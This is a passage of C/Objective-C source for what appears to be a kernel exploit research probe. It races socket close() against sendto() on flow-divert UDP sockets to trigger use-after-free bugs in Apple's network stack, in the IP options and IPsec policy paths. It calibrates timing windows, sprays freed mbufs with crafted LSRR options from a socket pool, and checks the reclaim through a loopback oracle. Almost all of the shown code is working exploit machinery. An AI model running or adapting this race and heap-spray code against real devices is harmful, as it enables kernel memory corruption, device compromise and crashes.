            uint64_t f_us = (flip_t - ts) / 1000;
            if (f_us < flip_min) flip_min = f_us;
            if (f_us > flip_max) flip_max = f_us;
            flip_sum += f_us;
            flip_n++;
            if (i < 12) {
                [[ProbeLog shared] log:@"snduaf: calib %d sendto_ret_us=%llu flip_from_sig_us=%llu",
                    i, (unsigned long long)((te - ts) / 1000), (unsigned long long)f_us];
            }
        } else {
            [[ProbeLog shared] log:@"snduaf: calib %d no flip within 3ms (sendto_ret_us=%llu)",
                i, (unsigned long long)((te - ts) / 1000)];
        }
        close(u);
        usleep(2000);
    }
    [[ProbeLog shared] log:@"snduaf: calib n=%d min_us=%llu max_us=%llu avg_us=%llu", flip_n,
        (unsigned long long)(flip_n ? flip_min : 0), (unsigned long long)flip_max,
        (unsigned long long)(flip_n ? flip_sum / (uint64_t)flip_n : 0)];

    // Start closer thread
    atomic_store(&g_closer_req, 0);
    atomic_store(&g_closer_done, 0);
    atomic_store(&g_closer_stop, 0);
    pthread_t cth;
    if (pthread_create(&cth, NULL, snd_closer_thread, NULL) != 0) {
        [[ProbeLog shared] log:@"snduaf: pthread_create closer failed"];
        close(kfd);
        return;
    }

    // Stage E delay sweep: ipsec4_getpolicybysock is reached later in
    // ip_output_list (0xa55eb3c) than ip_insertoptions, so sweep from a bit
    // before flip time up to flip_max + 1500us.
    uint64_t lo_us = 0, hi_us = 3000;
    if (flip_n) {
        lo_us = (flip_min > 100) ? flip_min - 100 : 0;
        hi_us = flip_max + 1500;
        if (hi_us < lo_us + 500) hi_us = lo_us + 500;
    }
    if (hi_us > 6000) hi_us = 6000;
    int nb = (int)((hi_us - lo_us) / 10);
    if (nb < 8) nb = 8;
    if (nb > SND_NBUCKET2) nb = SND_NBUCKET2;
    uint64_t step_us = (hi_us - lo_us + (uint64_t)nb - 1) / (uint64_t)nb;
    if (step_us < 1) step_us = 1;
    [[ProbeLog shared] log:@"snduaf: ipsecE start range=[%llu..%llu]us nb=%d step=%lluus reactive_unit=%u policy=%s",
        (unsigned long long)lo_us, (unsigned long long)hi_us, nb, (unsigned long long)step_us,
        reactive_unit, snd_ipsec_kind_name(race_ipsec_kind)];

    struct snd_bstat bs2[SND_NBUCKET2];
    memset(bs2, 0, sizeof bs2);
    uint64_t rounds = 0, token_fail = 0, send_fail = 0, close_err = 0, inside = 0, stuck = 0, detail_logs = 0;
    uint64_t cb_all[5] = {0};
    double t_start = snd_now_s();
    double t_end = t_start + SND_MAX_SECS;
    double t_last_log = t_start;
    int seq = 0;
    uint64_t tfail_logged = 0;

    while (snd_now_s() < t_end) {
        // No IP_OPTIONS here: opt==NULL so the known ip_insertoptions UAF trap
        // cannot fire; we target inp->inp_sp (IPsec policy) freed by detach.
        int u = snd_make_udp(&dst, 0, 1, NULL, NULL);
        if (u < 0) { token_fail++; continue; }
        int pe = 0;
        if (snd_set_ipsec_policy(u, race_ipsec_kind, &pe) != 0) {
            token_fail++;
            if (tfail_logged < 8) {
                tfail_logged++;
                [[ProbeLog shared] log:@"snduaf: ipsecE policy FAIL kind=%s errno=%d(%s) round=%llu",
                    snd_ipsec_kind_name(race_ipsec_kind), pe, strerror(pe), rounds];
            }
            close(u);
            if (token_fail > 2000) break;
            continue;
        }
        uint8_t tok[64];
        size_t tl = 0;
        uint32_t zero = 0;
        tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
        uint32_t aggb = htonl(1u << (reactive_unit - 1));
        tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
        errno = 0;
        int tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl);
        int te = errno;
        if (tr != 0) {
            token_fail++;
            if (tfail_logged < 8) {
                tfail_logged++;
                [[ProbeLog shared] log:@"snduaf: ipsecE token FAIL ret=%d errno=%d(%s) round=%llu", tr, te, strerror(te), rounds];
            }
            close(u);
            if (token_fail > 2000) break;
            continue;
        }

        int b = (int)(rounds % (uint64_t)nb);
        uint64_t jit = (uint64_t)(rand() % (int)(step_us * 1000));
        uint64_t delay_ns = (lo_us + (uint64_t)b * step_us) * 1000 + jit;
        if (delay_ns > hi_us * 1000) delay_ns = hi_us * 1000;
        int bidx = (int)((delay_ns / 1000 - lo_us) / step_us);
        if (bidx < 0) bidx = 0;
        if (bidx >= nb) bidx = nb - 1;

        atomic_store_explicit(&g_closer_fd, u, memory_order_relaxed);
        atomic_store_explicit(&g_closer_delay_ns, delay_ns, memory_order_relaxed);
        uint64_t tsig = snd_now_ns();
        atomic_store_explicit(&g_sig_ns, tsig, memory_order_relaxed);
        int myseq = ++seq;
        atomic_store_explicit(&g_closer_req, myseq, memory_order_release);

        errno = 0;
        ssize_t s1 = sendto(u, rpay, 1024, 0, (struct sockaddr *)&dst, sizeof dst);
        ssize_t s2 = (s1 == 1024) ? sendto(u, rpay, 1024, 0, (struct sockaddr *)&dst, sizeof dst) : -1;
        uint64_t tret = snd_now_ns();
        if (s1 != 1024 || s2 != 1024) send_fail++;

        uint64_t w0 = snd_now_ns();
        int done;
        for (;;) {
            done = atomic_load_explicit(&g_closer_done, memory_order_acquire);
            if (done == myseq) break;
            if (snd_now_ns() - w0 > 60000000ull) break; /* 60 ms */
            snd_pause();
        }
        if (done != myseq) {
            stuck++;
            [[ProbeLog shared] log:@"snduaf: closer STUCK seq=%d round=%llu fd=%d delay=%lluns", myseq, rounds, u, (unsigned long long)delay_ns];
            break;
        }
        uint64_t tc0 = atomic_load_explicit(&g_c0_ns, memory_order_relaxed);
        uint64_t tc1 = atomic_load_explicit(&g_c1_ns, memory_order_relaxed);
        int cerr = atomic_load_explicit(&g_closer_errno, memory_order_relaxed);

        double send_us = (double)(tret - tsig) / 1000.0;
        double close_us = (double)(tc1 - tc0) / 1000.0;
        int is_inside = (tc1 <= tret);
        if (is_inside) inside++;
        if (cerr != 0) {
            close_err++;
            if (close_err <= 8) {
                [[ProbeLog shared] log:@"snduaf: ipsecE close errno=%d(%s) round=%llu fd=%d", cerr, strerror(cerr), rounds, u];
            }
            close(u);
        }
        struct snd_bstat *st = &bs2[bidx];
        st->n++;
        if (is_inside) st->inside++;
        if (s1 != 1024 || s2 != 1024) st->send_err++;
        if (cerr != 0) st->close_err++;
        st->cb[snd_cbucket(close_us)]++;
        st->sum_send_us += (uint64_t)send_us;
        st->sum_close_us += (uint64_t)close_us;
        cb_all[snd_cbucket(close_us)]++;

        if (detail_logs < 24 || close_us > 200.0) {
            if (detail_logs < 48) {
                detail_logs++;
                [[ProbeLog shared] log:@"snduaf: e2=%llu delay=%.1fus send=%.1fus cstart=%+.1f cend=%+.1f close=%.1fus%s",
                    rounds, (double)delay_ns / 1000.0, send_us,
                    ((double)tc0 - (double)tsig) / 1000.0, ((double)tc1 - (double)tsig) / 1000.0,
                    close_us, is_inside ? " INSIDE-SENDTO" : ""];
            }
        }

        rounds++;
        double tn = snd_now_s();
        if (tn - t_last_log >= 1.0) {
            t_last_log = tn;
            [[ProbeLog shared] log:@"snduaf: e2 t=%.0fs rounds=%llu tfail=%llu sfail=%llu cerr=%llu inside=%llu | close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu",
                tn - t_start, rounds, token_fail, send_fail, close_err, inside,
                cb_all[0], cb_all[1], cb_all[2], cb_all[3], cb_all[4]];
            snd_write_last([NSString stringWithFormat:@"snduaf: ipsecE t=%.0fs rounds=%llu tfail=%llu sfail=%llu cerr=%llu inside=%llu",
                tn - t_start, rounds, token_fail, send_fail, close_err, inside]);
        }
    }

    atomic_store(&g_closer_stop, 1);
    atomic_fetch_add(&g_closer_req, 1);
    pthread_join(cth, NULL);

    [[ProbeLog shared] log:@"snduaf: ipsecE done rounds=%llu tfail=%llu sfail=%llu cerr=%llu inside=%llu stuck=%llu",
        rounds, token_fail, send_fail, close_err, inside, stuck];
    for (int i = 0; i < nb; i++) {
        struct snd_bstat *st = &bs2[i];
        if (!st->n) continue;
        [[ProbeLog shared] log:@"snduaf: bucketE %d delay~%llu-%lluus n=%llu inside=%llu sfail=%llu cerr=%llu close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu avg_send=%.1f avg_close=%.1f",
            i, (unsigned long long)(lo_us + (uint64_t)i * step_us),
            (unsigned long long)(lo_us + (uint64_t)(i + 1) * step_us),
            st->n, st->inside, st->send_err, st->close_err,
            st->cb[0], st->cb[1], st->cb[2], st->cb[3], st->cb[4],
            st->n ? (double)st->sum_send_us / (double)st->n : 0.0,
            st->n ? (double)st->sum_close_us / (double)st->n : 0.0];
    }

    snd_write_last(@"snduaf: ipsecE done");
    close(kfd);
    [[ProbeLog shared] log:@"snduaf: end"];
}

// ---------------------------------------------------------------------------
// Loopback oracle helpers for ProbeSndReclaim.
// Receiver gets record1 (payload 0x41) and record2 (payload 0x42) from
// provider's flow_divert_disable flush. Reclaim pool IP_OPTIONS uses an LSRR
// option (ipopt_dst = 127.0.0.1, option bytes after ip_pcbopts are a short
// LSRR that ip_dooptions drops because ip_acceptsourceroute==0), so:
//   record1 delivered        => provider used original 4-byte NOP/EOL options
//   record1 missing, rec2 got => provider used reclaimed pool LSRR options
//   neither                  => flow cancelled/close too early
// ---------------------------------------------------------------------------
#ifndef IP_RECVOPTS
#define IP_RECVOPTS 5
#endif
struct snd_rxcount {
    int total, rec1, rec2, other, opts;
};
static void snd_rx_drain(int rx, struct snd_rxcount *c) {
    memset(c, 0, sizeof *c);
    for (int i = 0; i < 256; i++) {
        uint8_t buf[2048];
        union {
            struct cmsghdr align;
            uint8_t raw[512];
        } ctl;
        memset(&ctl, 0, sizeof ctl);
        struct iovec iov;
        iov.iov_base = buf;
        iov.iov_len = sizeof buf;
        struct msghdr mh;
        memset(&mh, 0, sizeof mh);
        mh.msg_iov = &iov;
        mh.msg_iovlen = 1;
        mh.msg_control = ctl.raw;
        mh.msg_controllen = sizeof ctl.raw;
        ssize_t n = recvmsg(rx, &mh, MSG_DONTWAIT);
        if (n < 0) break;
        c->total++;
        if (n >= 1 && buf[0] == 0x41) c->rec1++;
        else if (n >= 1 && buf[0] == 0x42) c->rec2++;
        else c->other++;
        for (struct cmsghdr *cm = CMSG_FIRSTHDR(&mh); cm != NULL; cm = CMSG_NXTHDR(&mh, cm)) {
            if (cm->cmsg_level == IPPROTO_IP && cm->cmsg_type == IP_RECVOPTS &&
                cm->cmsg_len > CMSG_LEN(0)) {
                c->opts++;
            }
        }
    }
}

// One single-shot flow-divert disable on the loopback receiver, with explicit
// IP_OPTIONS bytes. Logs setsockopt result and whether record1 was delivered.
static void snd_loopback_single(struct sockaddr_in *dst, uint32_t group, int rx,
                                const char *tag, const uint8_t *opts, size_t optslen) {
    struct snd_rxcount c0;
    snd_rx_drain(rx, &c0);
    int u = snd_make_udp(dst, 0, 1, NULL, NULL);
    if (u < 0) {
        [[ProbeLog shared] log:@"snduafR: %s socket fail errno=%d", tag, errno];
        return;
    }
    errno = 0;
    int or_ = setsockopt(u, IPPROTO_IP, IP_OPTIONS, opts, (socklen_t)optslen);
    int oe = errno;
    [[ProbeLog shared] log:@"snduafR: %s IP_OPTIONS len=%zu ret=%d errno=%d(%s)",
        tag, optslen, or_, oe, strerror(oe)];
    if (or_ != 0) { close(u); return; }
    uint8_t tok[64];
    size_t tl = 0;
    uint32_t zero = 0;
    tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
    uint32_t aggb = htonl(1u << (group - 1));
    tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
    if (setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl) != 0) {
        [[ProbeLog shared] log:@"snduafR: %s token fail errno=%d", tag, errno];
        close(u);
        return;
    }
    static uint8_t pay1[1024];
    memset(pay1, 0x41, sizeof pay1);
    errno = 0;
    ssize_t sr = sendto(u, pay1, sizeof pay1, 0, (struct sockaddr *)dst, sizeof *dst);
    [[ProbeLog shared] log:@"snduafR: %s sendto(1024)->%zd errno=%d", tag, sr, errno];
    usleep(100000);
    struct snd_rxcount c;
    snd_rx_drain(rx, &c);
    [[ProbeLog shared] log:@"snduafR: %s rx total=%d rec1=%d rec2=%d other=%d opts_cmsg=%d",
        tag, c.total, c.rec1, c.rec2, c.other, c.opts];
    close(u);
}

// ---------------------------------------------------------------------------
// ProbeSndReclaim: inp_options UAF "safe reclaim" timing test.
// Same dangerous race as the original snduaf opt-UAF (race socket HAS
// IP_OPTIONS), but the closer thread, immediately after close(fd) returns,
// does setsockopt(IP_OPTIONS, 40B) on a pool of pre-created UDP sockets on the
// same CPU. If the freed options mbuf is reclaimed before provider's
// ip_output_list reads it, the bounds trap is avoided (no panic) and the race
// keeps running; if reclaim loses the scheduling race, the old panic occurs.
// ---------------------------------------------------------------------------
void ProbeSndReclaim(void) {
    [[ProbeLog shared] log:@"snduafR: start"];
    snd_write_last(@"snduafR: begin");

    int ie = 0;
    uint32_t fd_id = snd_resolve("com.apple.flow-divert", &ie);
    [[ProbeLog shared] log:@"snduafR: resolve flow-divert id=%u errno=%d", fd_id, ie];
    if (!fd_id) return;

    uint32_t kunit = 0;
    int ce = 0;
    int kfd = snd_connect_unit(fd_id, SND_FD_SENTINEL, &kunit, &ce);
    [[ProbeLog shared] log:@"snduafR: kctl connect sentinel -> %s fd=%d unit=%u errno=%d(%s)",
        kfd >= 0 ? "OK" : "FAIL", kfd, kunit, ce, strerror(ce)];
    if (kfd < 0) return;
    snd_send_group_init(kfd, "init");

    // Loopback receiver + destination (used as an in-band oracle for whether
    // provider's record1 carried the original options or the reclaimed pool LSRR).
    int rx = socket(AF_INET, SOCK_DGRAM, 0);
    if (rx < 0) {
        [[ProbeLog shared] log:@"snduafR: rx socket fail errno=%d", errno];
        close(kfd);
        return;
    }
    struct sockaddr_in rxaddr;
    memset(&rxaddr, 0, sizeof rxaddr);
    rxaddr.sin_len = sizeof rxaddr;
    rxaddr.sin_family = AF_INET;
    rxaddr.sin_port = 0;
    rxaddr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(rx, (struct sockaddr *)&rxaddr, sizeof rxaddr) != 0) {
        [[ProbeLog shared] log:@"snduafR: rx bind fail errno=%d", errno];
        close(rx);
        close(kfd);
        return;
    }
    socklen_t rxl = sizeof rxaddr;
    memset(&rxaddr, 0, sizeof rxaddr);
    if (getsockname(rx, (struct sockaddr *)&rxaddr, &rxl) != 0) {
        [[ProbeLog shared] log:@"snduafR: rx getsockname fail errno=%d", errno];
        close(rx);
        close(kfd);
        return;
    }
    int rx_on = 1;
    (void)setsockopt(rx, IPPROTO_IP, IP_RECVOPTS, &rx_on, sizeof rx_on);
    int rx_rb = 4 << 20;
    (void)setsockopt(rx, SOL_SOCKET, SO_RCVBUF, &rx_rb, sizeof rx_rb);
    int rx_fl = fcntl(rx, F_GETFL, 0);
    if (rx_fl >= 0) (void)fcntl(rx, F_SETFL, rx_fl | O_NONBLOCK);

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_len = sizeof dst;
    dst.sin_family = AF_INET;
    dst.sin_port = rxaddr.sin_port;
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    g_snd_ifindex = snd_find_ifindex(&dst, g_snd_ifname, sizeof g_snd_ifname);
    [[ProbeLog shared] log:@"snduafR: route ifindex=%d name=\"%s\" rxport=%u",
        g_snd_ifindex, g_snd_ifname, (unsigned)ntohs(rxaddr.sin_port)];

    // Find a reactive out-of-process flow-divert group (unit 1..30).
    uint32_t reactive_unit = 0;
    static uint8_t cpay[2048];
    memset(cpay, 0x43, sizeof cpay);
    for (uint32_t unit = 1; unit < 31 && reactive_unit == 0; unit++) {
        int su = snd_make_udp(&dst, 0, 1, NULL, NULL);
        if (su < 0) break;
        uint8_t tok[64];
        size_t tl = 0;
        uint32_t zero = 0;
        tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
        uint32_t aggb = htonl(1u << (unit - 1));
        tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
        if (setsockopt(su, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl) != 0) {
            close(su);
            continue;
        }
        errno = 0;
        ssize_t cs = sendto(su, cpay, 1024, 0, (struct sockaddr *)&dst, sizeof dst);
        if (cs != 1024) { close(su); continue; }
        usleep(80000);
        int soerr = -1;
        socklen_t sl = sizeof soerr;
        (void)getsockopt(su, SOL_SOCKET, SO_ERROR, &soerr, &sl);
        uint8_t tb[160];
        socklen_t tgl = sizeof tb;
        errno = 0;
        int tgr = getsockopt(su, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tb, &tgl);
        errno = 0;
        ssize_t v = sendto(su, cpay, 5, 0, (struct sockaddr *)&dst, sizeof dst);
        if (tgr != 0 && v == 5) reactive_unit = unit;
        close(su);
    }
    [[ProbeLog shared] log:@"snduafR: reactive_unit=%u", reactive_unit];
    if (reactive_unit == 0) {
        [[ProbeLog shared] log:@"snduafR: no reactive unit, stop"];
        snd_write_last(@"snduafR: no reactive unit");
        close(rx);
        close(kfd);
        return;
    }

    // Build option patterns and validate the loopback oracle with single-shot
    // flow-divert disables:
    //   optA = original 4-byte NOP,NOP,NOP,EOL (record1 should be delivered)
    //   g_spray_opts = 40-byte IP_OPTIONS starting with LSRR (first hop
    //     127.0.0.1). ip_pcbopts stores the first hop in ipopt_dst (+prefix),
    //     shortens LSRR to len 4; ip_dooptions on loopback input drops it
    //     because net.inet.ip.accept_sourceroute == 0. So if provider uses
    //     the reclaimed pool mbuf for record1, the receiver sees record2 only.
    uint8_t optA[4] = { 1, 1, 1, 0 };
    memset(g_spray_opts, 0, sizeof g_spray_opts);
    g_spray_opts[0] = 131; /* IPOPT_LSRR */
    g_spray_opts[1] = 8;
    g_spray_opts[2] = 4;
    g_spray_opts[3] = 127;
    g_spray_opts[4] = 0;
    g_spray_opts[5] = 0;
    g_spray_opts[6] = 1;
    g_spray_opts[7] = 0;
    g_spray_opts[8] = 1;
    g_spray_opts[9] = 1;
    g_spray_opts[10] = 1;
    g_spray_opts[11] = 0;
    g_spray_opts[12] = 1;
    g_spray_opts[13] = 1;
    g_spray_opts[14] = 1;
    g_spray_opts[15] = 0;
    {
        struct snd_rxcount rc0;
        snd_rx_drain(rx, &rc0);
        snd_loopback_single(&dst, reactive_unit, rx, "loopA", optA, sizeof optA);
        snd_loopback_single(&dst, reactive_unit, rx, "loopB", g_spray_opts, sizeof g_spray_opts);
        snd_rx_drain(rx, &rc0);
    }

    // Calibration: time from tsig to SO_FLOW_DIVERT_TOKEN cleared (approx unlock).
    static uint8_t rpay1[2048], rpay2[2048];
    memset(rpay1, 0x41, sizeof rpay1);
    memset(rpay2, 0x42, sizeof rpay2);
    uint64_t flip_min = ~0ull, flip_max = 0, flip_sum = 0;
    int flip_n = 0;
    for (int i = 0; i < 16; i++) {
        /* NO IP_OPTIONS here: calibration closes right after the flip
         * (provider udp_output unlocked window). With IP_OPTIONS this close
         * itself races ip_insertoptions and panics before the reclaim race
         * even starts. opt==NULL keeps that close harmless. Also wait 1ms
         * before close so provider's ip_output_list has finished. */
        int u = snd_make_udp(&dst, 0, 1, NULL, NULL);
        if (u < 0) break;
        uint8_t tok[64];
        size_t tl = 0;
        uint32_t zero = 0;
        tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
        uint32_t aggb = htonl(1u << (reactive_unit - 1));
        tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
        if (setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl) != 0) {
            close(u);
            continue;
        }
        uint64_t ts = snd_now_ns();
        ssize_t s1 = sendto(u, rpay1, 1024, 0, (struct sockaddr *)&dst, sizeof dst);
        ssize_t s2 = (s1 == 1024) ? sendto(u, rpay2, 1024, 0, (struct sockaddr *)&dst, sizeof dst) : -1;
        uint64_t te = snd_now_ns();
        if (s1 != 1024 || s2 != 1024) {
            close(u);
            continue;
        }
        uint64_t flip_t = 0;
        for (;;) {
            uint8_t tb[160];
            socklen_t tgl = sizeof tb;
            errno = 0;
            int r = getsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tb, &tgl);
            if (r != 0) { flip_t = snd_now_ns(); break; }
            if (snd_now_ns() - te > 3000000ull) break;
            for (int z = 0; z < 200; z++) snd_pause();
        }
        if (flip_t) {
            uint64_t f_us = (flip_t - ts) / 1000;
            if (f_us < flip_min) flip_min = f_us;
            if (f_us > flip_max) flip_max = f_us;
            flip_sum += f_us;
            flip_n++;
            if (i < 12) {
                [[ProbeLog shared] log:@"snduafR: calib %d sendto_ret_us=%llu flip_from_sig_us=%llu",
                    i, (unsigned long long)((te - ts) / 1000), (unsigned long long)f_us];
            }
        } else {
            [[ProbeLog shared] log:@"snduafR: calib %d no flip within 3ms", i];
        }
        usleep(1000);
        close(u);
        usleep(2000);
    }
    [[ProbeLog shared] log:@"snduafR: calib n=%d min_us=%llu max_us=%llu avg_us=%llu", flip_n,
        (unsigned long long)(flip_n ? flip_min : 0), (unsigned long long)flip_max,
        (unsigned long long)(flip_n ? flip_sum / (uint64_t)flip_n : 0)];

    {
        struct snd_rxcount rc0;
        snd_rx_drain(rx, &rc0);
    }

    // Pre-create reclaim pool sockets (IP_OPTIONS is applied by closer only;
    // g_spray_opts is the LSRR option pattern built above).
    int pool_ok = 0;
    for (int i = 0; i < SND_POOL_N; i++) {
        g_pool_fds[i] = socket(AF_INET, SOCK_DGRAM, 0);
        if (g_pool_fds[i] >= 0) pool_ok++;
    }
    atomic_store(&g_pool_n, SND_POOL_N);
    atomic_store(&g_spray_mode, 1);
    atomic_store(&g_spray_ok, 0);
    atomic_store(&g_c2_ns, 0);
    [[ProbeLog shared] log:@"snduafR: pool sockets ok=%d/%d", pool_ok, SND_POOL_N];
    if (pool_ok == 0) {
        close(rx);
        close(kfd);
        return;
    }

    atomic_store(&g_closer_req, 0);
    atomic_store(&g_closer_done, 0);
    atomic_store(&g_closer_stop, 0);
    pthread_t cth;
    if (pthread_create(&cth, NULL, snd_closer_thread, NULL) != 0) {
        [[ProbeLog shared] log:@"snduafR: pthread_create closer failed"];
        close(rx);
        close(kfd);
        return;
    }

    // Delay sweep like the original opt-UAF race: close should hit the socket
    // unlock window (flip time) so close() detach runs before ip_output_list
    // reads inp_options.
    uint64_t lo_us = 0, hi_us = 2000;
    if (flip_n) {
        lo_us = (flip_min > 200) ? flip_min - 200 : 0;
        hi_us = flip_max + 400;
        if (hi_us < lo_us + 200) hi_us = lo_us + 200;
    }
    if (hi_us > 5000) hi_us = 5000;
    int nb = (int)((hi_us - lo_us) / 10);
    if (nb < 8) nb = 8;
    if (nb > SND_NBUCKET2) nb = SND_NBUCKET2;
    uint64_t step_us = (hi_us - lo_us + (uint64_t)nb - 1) / (uint64_t)nb;
    if (step_us < 1) step_us = 1;
    [[ProbeLog shared] log:@"snduafR: race start range=[%llu..%llu]us nb=%d step=%lluus reactive_unit=%u pool=%d",
        (unsigned long long)lo_us, (unsigned long long)hi_us, nb, (unsigned long long)step_us,
        reactive_unit, SND_POOL_N];
    snd_write_last(@"snduafR: race start");

    struct snd_bstat bs[SND_NBUCKET2];
    memset(bs, 0, sizeof bs);
    uint64_t rounds = 0, token_fail = 0, send_fail = 0, close_err = 0, inside = 0, stuck = 0;
    uint64_t cb_all[5] = {0};
    uint64_t spray_ok_sum = 0, spray_us_sum = 0, spray_n = 0, spray_zero = 0;
    uint64_t rx_rec1 = 0, rx_rec2 = 0, rx_other = 0, rx_opts = 0;
    uint64_t rx_both = 0, rx_r2only = 0, rx_r1only = 0, rx_none = 0;
    double t_start = snd_now_s();
    double t_end = t_start + SND_MAX_SECS;
    double t_last_log = t_start;
    int seq = 0;
    uint64_t tfail_logged = 0, detail_logs = 0;

    while (snd_now_s() < t_end) {
        int u = snd_make_udp(&dst, 1, 1, NULL, NULL);
        if (u < 0) { token_fail++; continue; }
        uint8_t tok[64];
        size_t tl = 0;
        uint32_t zero = 0;
        tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
        uint32_t aggb = htonl(1u << (reactive_unit - 1));
        tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
        errno = 0;
        int tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl);
        int te = errno;
        if (tr != 0) {
            token_fail++;
            if (tfail_logged < 8) {
                tfail_logged++;
                [[ProbeLog shared] log:@"snduafR: token FAIL ret=%d errno=%d(%s) round=%llu",
                    tr, te, strerror(te), rounds];
            }
            close(u);
            if (token_fail > 2000) break;
            continue;
        }

        int b = (int)(rounds % (uint64_t)nb);
        uint64_t jit = (uint64_t)(rand() % (int)(step_us * 1000));
        uint64_t delay_ns = (lo_us + (uint64_t)b * step_us) * 1000 + jit;
        if (delay_ns > hi_us * 1000) delay_ns = hi_us * 1000;
        int bidx = (int)((delay_ns / 1000 - lo_us) / step_us);
        if (bidx < 0) bidx = 0;
        if (bidx >= nb) bidx = nb - 1;

        atomic_store_explicit(&g_closer_fd, u, memory_order_relaxed);
        atomic_store_explicit(&g_closer_delay_ns, delay_ns, memory_order_relaxed);
        uint64_t tsig = snd_now_ns();
        atomic_store_explicit(&g_sig_ns, tsig, memory_order_relaxed);
        int myseq = ++seq;
        atomic_store_explicit(&g_closer_req, myseq, memory_order_release);

        errno = 0;
        ssize_t s1 = sendto(u, rpay1, 1024, 0, (struct sockaddr *)&dst, sizeof dst);
        ssize_t s2 = (s1 == 1024) ? sendto(u, rpay2, 1024, 0, (struct sockaddr *)&dst, sizeof dst) : -1;
        uint64_t tret = snd_now_ns();
        if (s1 != 1024 || s2 != 1024) send_fail++;

        uint64_t w0 = snd_now_ns();
        int done;
        for (;;) {
            done = atomic_load_explicit(&g_closer_done, memory_order_acquire);
            if (done == myseq) break;
            if (snd_now_ns() - w0 > 60000000ull) break;
            snd_pause();
        }
        if (done != myseq) {
            stuck++;
            [[ProbeLog shared] log:@"snduafR: closer STUCK seq=%d round=%llu fd=%d delay=%lluns",
                myseq, rounds, u, (unsigned long long)delay_ns];
            break;
        }
        uint64_t tc0 = atomic_load_explicit(&g_c0_ns, memory_order_relaxed);
        uint64_t tc1 = atomic_load_explicit(&g_c1_ns, memory_order_relaxed);
        uint64_t tc2 = atomic_load_explicit(&g_c2_ns, memory_order_relaxed);
        int cerr = atomic_load_explicit(&g_closer_errno, memory_order_relaxed);
        int sok = atomic_load_explicit(&g_spray_ok, memory_order_relaxed);

        double send_us = (double)(tret - tsig) / 1000.0;
        double close_us = (double)(tc1 - tc0) / 1000.0;
        double spray_us = (tc2 >= tc1) ? (double)(tc2 - tc1) / 1000.0 : 0.0;
        int is_inside = (tc1 <= tret);
        if (is_inside) inside++;
        if (cerr != 0) {
            close_err++;
            if (close_err <= 8) {
                [[ProbeLog shared] log:@"snduafR: close errno=%d(%s) round=%llu fd=%d",
                    cerr, strerror(cerr), rounds, u];
            }
            close(u);
        }
        struct snd_bstat *st = &bs[bidx];
        st->n++;
        if (is_inside) st->inside++;
        if (s1 != 1024 || s2 != 1024) st->send_err++;
        if (cerr != 0) st->close_err++;
        st->cb[snd_cbucket(close_us)]++;
        st->sum_send_us += (uint64_t)send_us;
        st->sum_close_us += (uint64_t)close_us;
        cb_all[snd_cbucket(close_us)]++;
        spray_ok_sum += (uint64_t)(sok > 0 ? sok : 0);
        spray_us_sum += (uint64_t)spray_us;
        spray_n++;
        if (sok <= 0) spray_zero++;

        // Wait for provider to flush buffered records to the loopback receiver,
        // then drain and classify the oracle packets of this round.
        usleep(400);
        struct snd_rxcount rc;
        snd_rx_drain(rx, &rc);
        rx_rec1 += (uint64_t)rc.rec1;
        rx_rec2 += (uint64_t)rc.rec2;
        rx_other += (uint64_t)rc.other;
        rx_opts += (uint64_t)rc.opts;
        if (rc.rec1 > 0 && rc.rec2 > 0) rx_both++;
        else if (rc.rec1 == 0 && rc.rec2 > 0) rx_r2only++;
        else if (rc.rec1 > 0 && rc.rec2 == 0) rx_r1only++;
        else rx_none++;

        if (detail_logs < 32) {
            detail_logs++;
            [[ProbeLog shared] log:@"snduafR: r=%llu delay=%.1fus send=%.1fus cstart=%+.1f cend=%+.1f close=%.1fus spray=%.1fus sok=%d r1=%d r2=%d",
                rounds, (double)delay_ns / 1000.0, send_us,
                ((double)tc0 - (double)tsig) / 1000.0, ((double)tc1 - (double)tsig) / 1000.0,
                close_us, spray_us, sok, rc.rec1, rc.rec2];
        }

        rounds++;
        double tn = snd_now_s();
        if (tn - t_last_log >= 1.0) {
            t_last_log = tn;
            [[ProbeLog shared] log:@"snduafR: t=%.0fs rounds=%llu tfail=%llu sfail=%llu cerr=%llu inside=%llu spray_avg=%.1f spray_zero=%llu rx1=%llu rx2=%llu r2only=%llu r1only=%llu both=%llu none=%llu | close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu",
                tn - t_start, rounds, token_fail, send_fail, close_err, inside,
                spray_n ? (double)spray_ok_sum / (double)spray_n : 0.0, spray_zero,
                rx_rec1, rx_rec2, rx_r2only, rx_r1only, rx_both, rx_none,
                cb_all[0], cb_all[1], cb_all[2], cb_all[3], cb_all[4]];
            snd_write_last([NSString stringWithFormat:@"snduafR: t=%.0fs rounds=%llu rx1=%llu rx2=%llu r2only=%llu",
                tn - t_start, rounds, rx_rec1, rx_rec2, rx_r2only]);
        }
    }

    atomic_store(&g_spray_mode, 0);
    atomic_store(&g_closer_stop, 1);
    atomic_fetch_add(&g_closer_req, 1);
    pthread_join(cth, NULL);

